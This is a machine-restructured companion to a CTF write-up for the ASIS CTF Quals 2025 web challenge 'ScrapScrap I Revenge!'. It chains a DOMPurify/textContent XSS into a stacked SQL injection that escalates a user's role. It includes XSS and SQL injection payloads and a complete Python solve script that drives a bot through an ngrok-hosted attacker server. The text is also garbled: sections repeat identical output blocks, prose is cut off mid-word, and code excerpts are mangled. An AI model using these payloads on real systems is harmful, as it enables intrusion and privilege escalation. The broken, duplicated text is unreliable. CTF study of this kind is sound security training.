# ScrapScrap I Revenge!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B1DA57437DCBB20`
> Repository: siunam321/CTF-Writeups
> Original path: ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** ASIS CTF Quals 2025
**Difficulty:** 

## Description

Solved by: @siunam 24 solves / 164 points Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Solved by: @siunam 24 solves / 164 points Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for ScrapScrap I Revenge! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Source Code Review (command 2)
- CSRF to SQL Injection?!
- XSS to SQL Injection

## Tools

burpsuite, python, strings, file, docker

## Phases

### exploitation: Source Code Review

In this challenge, we can download a file: In this challenge, the application is written in JavaScript with Express.js web application framework. First off, where's the flag? What's the objective of this challenge? If we go to challenge/src/views/scrap.ejs, we can see that if user object attribute username is not string superbot, the flag will be rendered: With that said, we need to somehow render this scrap.ejs view (template) and our username is not superbot. In challenge/src/routes/scraper.js

```javascript
function requireAuth(req, res, next) {
  if (!req.session.user) {
    req.session.flash = { type: 'error', message: 'Please log in.' };
    return res.redirect('/login');
  }
  next();
}
```

**Expected:** ┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|13:56:28(HKT)]
└> file ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz 
ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz: XZ compressed data, checksum CRC64
┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|13:56:31(HKT)]
└> tar -v --extract --file ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz 
ScrapScrap_Revenge/
ScrapScrap_Revenge/docker-compose.yml
ScrapScrap_Revenge/challenge/
ScrapScrap_Revenge/challenge/Dockerfile
ScrapScrap_Revenge/challenge/flag.txt
[...]
ScrapScrap_Revenge/challenge/src/services/
ScrapScrap_Revenge/challenge/src/services/scraper.js
ScrapScrap_Revenge/challenge/src/services/bot.js
...

	Goodjob, the flag is: <REDACTED_FLAG>

	Welcome owner :heart:

[...]
...
const express = require('express');
const { requireAuth } = require('../middleware');
[...]
const router = express.Router();

router.get('/', requireAuth, async (req, res) => {
  res.render('scrap');
});
...
const express = require('express');
[...]
const { requireUser } = require('./

### exploitation: Source Code Review (command 2)

In this challenge, we can download a file: In this challenge, the application is written in JavaScript with Express.js web application framework. First off, where's the flag? What's the objective of this challenge? If we go to challenge/src/views/scrap.ejs, we can see that if user object attribute username is not string superbot, the flag will be rendered: With that said, we need to somehow render this scrap.ejs view (template) and our username is not superbot. In challenge/src/routes/scraper.js

```javascript
function exec(sql) {
  return getDb().then(db => new Promise((resolve, reject) => {
    db.exec(sql, (err) => err ? reject(err) : resolve());
  }));
}
```

**Expected:** ┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|13:56:28(HKT)]
└> file ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz 
ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz: XZ compressed data, checksum CRC64
┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|13:56:31(HKT)]
└> tar -v --extract --file ScrapScrap_Revenge_61241d35bfb954b115f46da4c0dddb20b2916f79.txz 
ScrapScrap_Revenge/
ScrapScrap_Revenge/docker-compose.yml
ScrapScrap_Revenge/challenge/
ScrapScrap_Revenge/challenge/Dockerfile
ScrapScrap_Revenge/challenge/flag.txt
[...]
ScrapScrap_Revenge/challenge/src/services/
ScrapScrap_Revenge/challenge/src/services/scraper.js
ScrapScrap_Revenge/challenge/src/services/bot.js
...

	Goodjob, the flag is: <REDACTED_FLAG>

	Welcome owner :heart:

[...]
...
const express = require('express');
const { requireAuth } = require('../middleware');
[...]
const router = express.Router();

router.get('/', requireAuth, async (req, res) => {
  res.render('scrap');
});
...
const express = require('express');
[...]
const { requireUser } = require('./

### exploitation: CSRF to SQL Injection?!

Since POST route /debug/create_log doesn't have any CSRF protection, maybe we can perform SQL injection via CSRF? But wait... The session cookie has attribute sameSite and it's set to lax: If it's set to lax, only requests that are originating from the same site, or cross-site requests that are a top-level navigation AND the request method is safe, which are GET, HEAD, or OPTIONS. Unfortunately, route /debug/create_log only accepts method POST, which is NOT a safe method. Therefore, we can't per

**Expected:** const session = require('express-session');
const SQLiteStore = require('connect-sqlite3')(session);
[...]
app.use(session({
  store: new SQLiteStore({ db: 'sessions.sqlite', dir: path.join(__dirname, 'data') }),
  secret: <REDACTED_SECRET>'hex'),
  resave: false,
  saveUninitialized: false,
  cookie: { httpOnly: true, sameSite: 'lax' }
}));

### exploitation: XSS to SQL Injection

With that said, the POST request to /debug/create_log should be same site only. To achieve this, maybe we'll need to find a XSS vulnerability! If we search for common sinks for XSS, such as innerHTML, we can see the following in challenge/src/public/checker.js: Hmm... If we can control element ID msg_url's attribute textContent, then we can achieve XSS! This function is called by function main: If GET parameter url is provided, it'll first set a timeout, which will call function somethingWentWro

Documented artifact:

    I'm in the p tag!
    I'm in the p tag's i tag!

**Expected:** function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  const params = new URLSearchParams(window.location.search);
  const url = params.get("url");
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}

main();
...
async function main() {
  [...]
  if(url) {
    [...]
    let url_cleaned = DOMPurify.sanitize(url);
    document.getElementById("msg_url").innerHTML = url_cleaned;
    [...]
  } else {
    [...]
  }
}
...
/*! @license DOMPurify 3.2.6 | (c) Cure53 and other contributors | Released under the Apache license 2.0 and Mozilla Public License 2.0 | github.com/cure53/DOMPurify/blob/3.2.6/LICENSE */
[...]
...
function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  [...]
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}
...
async function main() {
  [...]
  if(url) {
    [...]

### exploitation: XSS to SQL Injection (command 2)

With that said, the POST request to /debug/create_log should be same site only. To achieve this, maybe we'll need to find a XSS vulnerability! If we search for common sinks for XSS, such as innerHTML, we can see the following in challenge/src/public/checker.js: Hmm... If we can control element ID msg_url's attribute textContent, then we can achieve XSS! This function is called by function main: If GET parameter url is provided, it'll first set a timeout, which will call function somethingWentWro

```javascript
document.getElementById("msg_url").textContent
// "
//     I'm in the p tag!
//     I'm in the p tag's i tag!
// "
```

**Expected:** function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  const params = new URLSearchParams(window.location.search);
  const url = params.get("url");
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}

main();
...
async function main() {
  [...]
  if(url) {
    [...]
    let url_cleaned = DOMPurify.sanitize(url);
    document.getElementById("msg_url").innerHTML = url_cleaned;
    [...]
  } else {
    [...]
  }
}
...
/*! @license DOMPurify 3.2.6 | (c) Cure53 and other contributors | Released under the Apache license 2.0 and Mozilla Public License 2.0 | github.com/cure53/DOMPurify/blob/3.2.6/LICENSE */
[...]
...
function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  [...]
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}
...
async function main() {
  [...]
  if(url) {
    [...]

### exploitation: XSS to SQL Injection (command 3)

With that said, the POST request to /debug/create_log should be same site only. To achieve this, maybe we'll need to find a XSS vulnerability! If we search for common sinks for XSS, such as innerHTML, we can see the following in challenge/src/public/checker.js: Hmm... If we can control element ID msg_url's attribute textContent, then we can achieve XSS! This function is called by function main: If GET parameter url is provided, it'll first set a timeout, which will call function somethingWentWro

Documented artifact:
img src onerror=alert(origin)>

**Expected:** function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  const params = new URLSearchParams(window.location.search);
  const url = params.get("url");
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}

main();
...
async function main() {
  [...]
  if(url) {
    [...]
    let url_cleaned = DOMPurify.sanitize(url);
    document.getElementById("msg_url").innerHTML = url_cleaned;
    [...]
  } else {
    [...]
  }
}
...
/*! @license DOMPurify 3.2.6 | (c) Cure53 and other contributors | Released under the Apache license 2.0 and Mozilla Public License 2.0 | github.com/cure53/DOMPurify/blob/3.2.6/LICENSE */
[...]
...
function somethingWentWrong() {
  let url = document.getElementById("msg_url").textContent;
  [...]
  error.innerHTML = `Something went wrong while scrapping ${url}`;
}
...
async function main() {
  [...]
  if(url) {
    setTimeout(() => {
      somethingWentWrong();
    }, 8000);
    [...]
  } else {
    [...]
  }
}
...
async function main() {
  [...]
  if(url) {
    [...]

### exploitation: SQL Injection

Unfortunately, the SQL injection part is not that straight forward: As we can see, the payload can't have / and - character, and the length must be less than 51. Let's start with small. Can we bypass the length check? Sadly, it also validates the type must be string. So, we can't use tricks like passing an object or array like this: We also can't use character -, which is useful for commenting out the invalid syntax. To bypass this, maybe we could use the multi-line comment syntax, /* ... */. Fo

Documented artifact:
url[]=payload_here
// -> url=['payload_here']

**Expected:** router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length  {});
    }
    [...]
  } else {
    [...]
  }
});
...
router.post('/login', async (req, res) => {
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
[...]
router.get('/me', requireAuth, (req, res) => {
  res.json(req.session.user);
})

### exploitation: SQL Injection (command 2)

Unfortunately, the SQL injection part is not that straight forward: As we can see, the payload can't have / and - character, and the length must be less than 51. Let's start with small. Can we bypass the length check? Sadly, it also validates the type must be string. So, we can't use tricks like passing an object or array like this: We also can't use character -, which is useful for commenting out the invalid syntax. To bypass this, maybe we could use the multi-line comment syntax, /* ... */. Fo

Documented artifact:
');UPDATE users SET role="user" WHERE id=1;SELECT

**Expected:** router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length  {});
    }
    [...]
  } else {
    [...]
  }
});
...
router.post('/login', async (req, res) => {
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
[...]
router.get('/me', requireAuth, (req, res) => {
  res.json(req.session.user);
})

### exploitation: SQL Injection (command 3)

Unfortunately, the SQL injection part is not that straight forward: As we can see, the payload can't have / and - character, and the length must be less than 51. Let's start with small. Can we bypass the length check? Sadly, it also validates the type must be string. So, we can't use tricks like passing an object or array like this: We also can't use character -, which is useful for commenting out the invalid syntax. To bypass this, maybe we could use the multi-line comment syntax, /* ... */. Fo

Documented artifact:
INSERT INTO logs
VALUES('');UPDATE users SET role="user" WHERE id=1;SELECT');
SELECT *
FROM logs
WHERE entry = '');UPDATE users SET role="user" WHERE id=1;SELECT'
LIMIT 1;

**Expected:** router.post('/debug/create_log', requireAuth, (req, res) => {
  if(req.session.user.role === "user") {
    //rework this with the new sequelize schema
    if(req.body.log !== undefined
      && !req.body.log.includes('/')
      && !req.body.log.includes('-')
      && req.body.log.length  {});
    }
    [...]
  } else {
    [...]
  }
});
...
router.post('/login', async (req, res) => {
  [...]
  req.session.user = { id: user.id, username: user.username, data_dir: user.data_dir, scrap_dir: user.scrap_dir, role: user.role };
  [...]
});
[...]
router.get('/me', requireAuth, (req, res) => {
  res.json(req.session.user);
})

### exploitation: Exploitation

Armed with above information, we can get the flag by: 1. Register and login as a new user 2. Get our user ID 3. Build our XSS payload and send it to the superbot via POST request /checker/visit 4. Logout and log back to our account 5. Get the flag in /scrap To automate the above steps, I've written the following Python solve script: solve.py Setup port forwarding via ngrok Run the solve script Flag: <REDACTED_FLAG>

```python
from string import ascii_letters
from flask import Flask
from time import sleep
from threading import Thread
import requests
import random
import urllib.parse
import re

ATTACKER_SLEEP_ENDPOINT = '/sleep'
SLEEP_TIME_SECOND = 10
app = Flask(__name__)

@app.route(ATTACKER_SLEEP_ENDPOINT)
def sleepPls():
    sleep(SLEEP_TIME_SECOND)
    return ''
    
class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.username = self.password = <REDACTED_SECRET>
        self.session = requests.session()
        self.REGISTER_ENDPOINT = '/register'
        self.LOGIN_ENDPOINT = '/login'
        self.SHOW_USER_DETAILS_ENDPOINT = '/me'
        self.CHECKER_ENDPOINT = '/checker'
        self.BOT_REPORTING_ENDPOINT = '/checker/visit'
        self.LOGOUT_ENDPOINT = '/logout'
        self.SCRAP_ENDPOINT = '/scrap'
        self.APP_URL = 'http://localhost:3000'
        self.FLAG_REGEX = re.compile(r'(<REDACTED_FLAG>')

    @staticmethod
    def generateRandomString(length):
        return ''.join(random.choice(ascii_letters) for _ in range(length))

    @staticmethod
    def hexlify(string, prefix='\\x'):
        return ''.join([f'{prefix}{byte:02x}' for byte in string.encode()])

    def register(self):
        print(f'[*] Registering new user {self.username} with password "{self.password}"...')
        data = {
            'username': self.username,
            'password': self.password
        }
        self.session.post(f'{self.baseUrl}{self.REGISTER_ENDPOINT}', data=data, allow_redirects=False)

    def login(self):
        print(f'[*] Logging in as user {self.username}...')
        data = {
            'username': self.username,
            'password': self.password
        }
        self.session.post(f'{self.baseUrl}{self.LOGIN_ENDPOINT}', data=data, allow_redirects=False)

    def getOurUserDetails(self):
        return self.session.get(f'{self.baseUrl}{self.SHOW_USER_DETAILS_ENDPOINT}').json()

    def constructBotVisitUrl(self, userId, attackerDomain):
        sqlInjectionPayload = f'\');UPDATE users SET role="user" WHERE id={userId};SELECT'
        if (sqlInjectionPayloadLength := len(sqlInjectionPayload)) > 50:
            print(f'[*] Our SQL injection payload is too long: {sqlInjectionPayloadLength}')
            exit()

        javaScriptPayload = f'fetch(\'/debug/create_log\', {{ method: \'POST\', body: new URLSearchParams({{ \'log\': \'{Solver.hexlify(sqlInjectionPayload)}\' }})}})'
        xssPayload = urllib.parse.quote(f'img src onerror="eval({javaScriptPayload})">')

        botAppUrl = f'{self.APP_URL}{self.CHECKER_ENDPOINT}'
        attackerUrl = f'http://{attackerDomain}{ATTACKER_SLEEP_ENDPOINT}{urllib.parse.quote("?payload=")}{xssPayload}'
        visitUrl = f'{botAppUrl}?url={attackerUrl}'
        return visitUrl

    def startWebServer(self):
        print('[*] Starting our web server...')
        thread = Thread(target=app.run, args=('0.0.0.0',))
        thread.start()

    def reportToBot(self, url):
        print(f'[*] Visiting URL for bot: {url}')
        data = { 'url': url }
        self.session.post(f'{self.baseUrl}{self.BOT_REPORTING_ENDPOINT}', data=data, proxies={ 'http': 'http://localhost:8080' })

    def logout(self):
        print(f'[*] Logging out as user {self.username}...')
        self.session.post(f'{self.baseUrl}{self.LOGOUT_ENDPOINT}')

    def getFlag1(self):
        responseText = self.session.get(f'{self.baseUrl}{self.SCRAP_ENDPOINT}').text
        if (flagMatch := self.FLAG_REGEX.search(responseText)) is None:
            print(f'[-] Unable to find the flag. Response text:\n{responseText}')
            exit()

        return flagMatch.group(1)

    def escalateToUserRole(self, attackerDomain):
        self.register()
        self.login()

        user = self.getOurUserDetails()
        print(f'[*] User ID: {user["id"]} | Role: {user["role"]}')
        botUrl = self.constructBotVisitUrl(user['id'], attackerDomain)

        self.startWebServer()
        self.reportToBot(botUrl)

        self.logout()
        self.login()
        user = self.getOurUserDetails()
        print(f'[*] User ID: {user["id"]} | Role: {user["role"]}')
        if user['role'] != 'user':
            print('[-] Our user doesn\'t have role "user"')
            exit()

        flag1 = self.getFlag1()
        print(f'[+] Flag 1: {flag1}')

    def solve(self, attackerDomain):
        self.escalateToUserRole(attackerDomain)

if __name__ == '__main__':
    baseUrl = 'http://localhost:4000' # for local testing
    # baseUrl = 'http://{target_ip}:4000'
    solver = Solver(baseUrl)

    attackerDomain = '0.tcp.ap.ngrok.io:14148'
    solver.solve(attackerDomain)
```

**Expected:** ┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|19:05:49(HKT)]
└> ngrok tcp 5000
[...]
Forwarding                    tcp://0.tcp.ap.ngrok.io:14148 -> localhost:5000                             
[...]
...
┌[siunam@~/ctf/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge!]-[2025/09/09|19:07:28(HKT)]
└> python3 solve.py
[*] Registering new user UZhSdAQNFB with password "UZhSdAQNFB"...
[*] Logging in as user UZhSdAQNFB...
[*] User ID: 28 | Role: demo
[*] Starting our web server...
[*] Visiting URL for bot: http://localhost:3000/checker?url=http://0.tcp.ap.ngrok.io:14148/sleep%3Fpayload%3D%3C%3Ci%3Eimg%20src%20onerror%3D%22eval%28fetch%28%27/debug/create_log%27%2C%20%7B%20method%3A%20%27POST%27%2C%20body%3A%20new%20URLSearchParams%28%7B%20%27log%27%3A%20%27%5Cx27%5Cx29%5Cx3b%5Cx55%5Cx50%5Cx44%5Cx41%5Cx54%5Cx45%5Cx20%5Cx75%5Cx73%5Cx65%5Cx72%5Cx73%5Cx20%5Cx53%5Cx45%5Cx54%5Cx20%5Cx72%5Cx6f%5Cx6c%5Cx65%5Cx3d%5Cx22%5Cx75%5Cx73%5Cx65%5Cx72%5Cx22%5Cx20%5Cx57%5Cx48%5Cx45%5Cx52%5Cx45%5Cx20%5Cx69%5Cx64%5Cx3d%5Cx32%5Cx38%5Cx3b%5Cx53%5Cx45%5Cx4c%5Cx45%5Cx43%5Cx54%27%20%7D%29%7D%29%29%22%3C/i%3E%3E
[...]
[*] Logging out as user UZhSdAQNFB...
[*] Logging in as user UZhSdAQNFB...
[

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ASIS-CTF-Quals-2025/Web/ScrapScrap-I-Revenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
